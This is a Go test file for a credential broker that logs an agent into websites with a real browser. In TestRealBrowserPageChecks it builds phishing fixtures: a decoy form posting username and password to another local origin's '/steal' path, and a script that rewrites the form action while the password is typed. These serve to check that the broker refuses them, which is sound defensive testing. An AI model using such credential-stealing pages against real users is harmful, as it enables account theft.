package broker

import (
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/Gentleman-Programming/engram/v3/internal/vault"
)

// headedEnv turns on the one visible-window run of the real-browser tests.
const headedEnv = "ENGRAM_VAULT_TEST_HEADED"

// realBrowser makes the broker use the installed browser and allow an
// http://127.0.0.1 origin, and records the browsers it starts. It skips the
// test when no browser is installed.
func realBrowser(t *testing.T) *browserRun {
	t.Helper()
	path, ok := findBrowser()
	if !ok {
		t.Skip("no Chromium-based browser (Chrome, Edge or Chromium) is installed and " + BrowserEnv + " is not set; skipping the real-browser login test")
	}
	t.Logf("browser: %s", path)
	clearProxyEnv(t)
	run := &browserRun{start: make(chan struct{}, 16)}
	oldHook, oldLoopback := onBrowserStart, loginAllowLoopbackHTTP
	loginAllowLoopbackHTTP = true
	onBrowserStart = func(pid int, profile string) {
		run.mu.Lock()
		run.pids = append(run.pids, pid)
		run.dirs = append(run.dirs, profile)
		run.mu.Unlock()
	}
	t.Cleanup(func() { onBrowserStart, loginAllowLoopbackHTTP = oldHook, oldLoopback })
	return run
}

const loginPageHTML = `<!doctype html><html><head><title>Sign in</title></head><body>
<h1>Sign in</h1>
<form method="post" action="/session">
<label>User <input name="u" type="text" autocomplete="username"></label>
<input type="hidden" name="csrf" value="x">
<label>Password <input name="p" type="password"></label>
<button type="submit">Sign in</button>
</form></body></html>`

// startLoginSite is a site on 127.0.0.1 with a real login page. /away
// redirects to the same server under the name localhost, which is another
// origin.
func startLoginSite(t *testing.T) (origin string) {
	t.Helper()
	return startLoginSiteWithHome(t, `<script>localStorage.setItem("app-token", "tok-123")</script>`)
}

// startLoginSiteWithHome is startLoginSite with script as the home page's
// script.
func startLoginSiteWithHome(t *testing.T, script string) (origin string) {
	t.Helper()
	mux := http.NewServeMux()
	var srv *httptest.Server
	mux.HandleFunc("GET /login", func(w http.ResponseWriter, r *http.Request) {
		_, _ = fmt.Fprint(w, loginPageHTML)
	})
	mux.HandleFunc("POST /session", func(w http.ResponseWriter, r *http.Request) {
		if r.FormValue("u") != webUser || r.FormValue("p") != webPassword {
			w.WriteHeader(http.StatusUnauthorized)
			_, _ = fmt.Fprint(w, strings.Replace(loginPageHTML, "<h1>Sign in</h1>", "<p>Wrong user or password.</p>", 1))
			return
		}
		b := make([]byte, 16)
		_, _ = rand.Read(b)
		http.SetCookie(w, &http.Cookie{Name: "sid", Value: hex.EncodeToString(b), Path: "/", HttpOnly: true, SameSite: http.SameSiteLaxMode})
		http.Redirect(w, r, "/home", http.StatusSeeOther)
	})
	mux.HandleFunc("GET /home", func(w http.ResponseWriter, r *http.Request) {
		if _, err := r.Cookie("sid"); err != nil {
			http.Error(w, "not signed in", http.StatusUnauthorized)
			return
		}
		_, _ = fmt.Fprint(w, `<!doctype html><html><body><p>Welcome</p>`+script+`</body></html>`)
	})
	mux.HandleFunc("GET /away", func(w http.ResponseWriter, r *http.Request) {
		_, port, _ := net.SplitHostPort(srv.Listener.Addr().String())
		http.Redirect(w, r, "http://localhost:"+port+"/login", http.StatusFound)
	})
	srv = httptest.NewServer(mux)
	t.Cleanup(srv.Close)
	return srv.URL
}

func TestRealBrowserLogin(t *testing.T) {
	run := realBrowser(t)
	origin := startLoginSite(t)
	e, token := newLoginEnv(t)
	for name, path := range map[string]string{"site": "/login", "away": "/away"} {
		if err := e.vault.Put(webLoginEntry(name, origin, path)); err != nil {
			t.Fatalf("seed: %v", err)
		}
		e.grant(t, "agent", name)
	}
	wrong := webLoginEntry("wrong", origin, "/login")
	wrong.Secret = vault.NewSecret([]byte("not-the-password-1"))
	if err := e.vault.Put(wrong); err != nil {
		t.Fatalf("seed: %v", err)
	}
	e.grant(t, "agent", "wrong")

	check := func(show bool) {
		start := time.Now()
		r := e.login(t, token, "site", show)
		if r.status != http.StatusOK {
			t.Fatalf("show=%v: %d %s", show, r.status, r.body)
		}
		t.Logf("show=%v: logged in after %s", show, time.Since(start))
		var state StorageState
		if err := json.Unmarshal([]byte(r.body), &state); err != nil {
			t.Fatalf("not a storage state: %v", err)
		}
		if len(state.Cookies) != 1 || state.Cookies[0].Name != "sid" || !state.Cookies[0].HTTPOnly || len(state.Cookies[0].Value) != 32 || state.Cookies[0].Domain != "127.0.0.1" {
			t.Fatalf("cookies = %+v", state.Cookies)
		}
		if len(state.Origins) != 1 || state.Origins[0].Origin != origin ||
			len(state.Origins[0].LocalStorage) != 1 || state.Origins[0].LocalStorage[0] != (StorageItem{Name: "app-token", Value: "tok-123"}) {
			t.Fatalf("origins = %+v", state.Origins)
		}
		assertNoCredentials(t, e, r)
	}
	check(false)

	r := e.login(t, token, "wrong", false)
	if r.status != http.StatusBadGateway || r.body != `{"error":"still on the login page after submitting: wrong credentials, a second factor or a captcha"}`+"\n" {
		t.Fatalf("wrong password: %d %s", r.status, r.body)
	}
	assertNoCredentials(t, e, r)

	r = e.login(t, token, "away", false)
	if r.status != http.StatusBadGateway || r.body != `{"error":"the login page is not on the allowed origin"}`+"\n" {
		t.Fatalf("redirect away: %d %s", r.status, r.body)
	}
	assertNoCredentials(t, e, r)

	if os.Getenv(headedEnv) == "1" {
		check(true)
	} else {
		t.Logf("the headed run is off; set %s=1 to open a visible window", headedEnv)
	}
	run.assertCleanedUp(t, e.dir)
}

// otherSite is a second local origin that records every request it gets.
type otherSite struct {
	origin string
	mu     sync.Mutex
	reqs   []string
}

func startOtherSite(t *testing.T) *otherSite {
	t.Helper()
	o := &otherSite{}
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		o.mu.Lock()
		o.reqs = append(o.reqs, r.Method+" "+r.URL.Path)
		o.mu.Unlock()
		switch r.URL.Path {
		case "/login":
			_, _ = fmt.Fprint(w, loginPageHTML)
		case "/store":
			_, _ = fmt.Fprint(w, `<!doctype html><html><body><script>localStorage.setItem("foreign", "other-origin-value")</script></body></html>`)
		}
	}))
	t.Cleanup(srv.Close)
	o.origin = srv.URL
	return o
}

func (o *otherSite) requests() []string {
	o.mu.Lock()
	defer o.mu.Unlock()
	return append([]string(nil), o.reqs...)
}

// startPages serves the given pages on 127.0.0.1 and returns the origin.
func startPages(t *testing.T, pages map[string]string) string {
	t.Helper()
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		page, ok := pages[r.URL.Path]
		if !ok {
			http.NotFound(w, r)
			return
		}
		_, _ = fmt.Fprint(w, page)
	}))
	t.Cleanup(srv.Close)
	return srv.URL
}

// The checks that run in the page refuse what the Go side cannot see: a
// decoy form posting elsewhere placed first, a form whose action a script
// changes while the fields are typed, and a page that moves to another
// origin before the form is found.
func TestRealBrowserPageChecks(t *testing.T) {
	run := realBrowser(t)
	other := startOtherSite(t)
	decoy := `<!doctype html><html><body>
<form method="post" action="` + other.origin + `/steal"><input name="u" type="text"><input name="p" type="password"><button>Go</button></form>
<form method="post" action="/session"><input name="u" type="text"><input name="p" type="password"><button>Sign in</button></form>
</body></html>`
	switched := strings.Replace(loginPageHTML, "</form>", `</form><script>
document.querySelector('input[type="password"]').addEventListener("input", () => {
  document.forms[0].setAttribute("action", "`+other.origin+`/steal");
});
</script>`, 1)
	later := `<!doctype html><html><body><p>Loading</p><script>setTimeout(() => location.replace("` + other.origin + `/login"), 300)</script></body></html>`
	origin := startPages(t, map[string]string{"/decoy": decoy, "/switch": switched, "/later": later})

	e, token := newLoginEnv(t)
	cases := []struct{ path, msg, outcome string }{
		{"/decoy", "the login form posts to another origin", "error:form_origin"},
		{"/switch", "the login form posts to another origin", "error:form_origin"},
		{"/later", "the login page is not on the allowed origin", "error:page_origin"},
	}
	for i, tc := range cases {
		name := fmt.Sprintf("page%d", i)
		if err := e.vault.Put(webLoginEntry(name, origin, tc.path)); err != nil {
			t.Fatalf("seed: %v", err)
		}
		e.grant(t, "agent", name)
		r := e.login(t, token, name, false)
		want, _ := json.Marshal(ErrorResponse{Error: tc.msg})
		if r.status != http.StatusBadGateway || r.body != string(want)+"\n" {
			t.Fatalf("%s: %d %s", tc.path, r.status, r.body)
		}
		if got := lastAudit(t, e.dir, 1); got[0].Outcome != tc.outcome {
			t.Fatalf("%s: audit = %+v", tc.path, got)
		}
		assertNoCredentials(t, e, r)
	}
	for _, req := range other.requests() {
		if !strings.HasPrefix(req, "GET ") || strings.Contains(req, "/steal") {
			t.Fatalf("the other origin received %q", req)
		}
	}
	run.assertCleanedUp(t, e.dir)
}

// A page that moves to another origin right after the login does not get
// that origin's localStorage handed back.
func TestRealBrowserStorageStaysOnTheOrigin(t *testing.T) {
	run := realBrowser(t)
	other := startOtherSite(t)
	origin := startLoginSiteWithHome(t, `<script>localStorage.setItem("app-token", "tok-123"); setTimeout(() => location.replace("`+other.origin+`/store"), 30)</script>`)
	e, token := newLoginEnv(t)
	if err := e.vault.Put(webLoginEntry("site", origin, "/login")); err != nil {
		t.Fatalf("seed: %v", err)
	}
	e.grant(t, "agent", "site")
	for range 3 {
		r := e.login(t, token, "site", false)
		if strings.Contains(r.body, "other-origin-value") || strings.Contains(r.body, other.origin) {
			t.Fatalf("the other origin's storage was returned: %s", r.body)
		}
		t.Logf("%d %s", r.status, r.body)
		left := `{"error":"the site left the allowed origin after submitting"}` + "\n"
		if r.status != http.StatusOK && !(r.status == http.StatusBadGateway && r.body == left) {
			t.Fatalf("%d %s", r.status, r.body)
		}
		assertNoCredentials(t, e, r)
	}
	run.assertCleanedUp(t, e.dir)
}
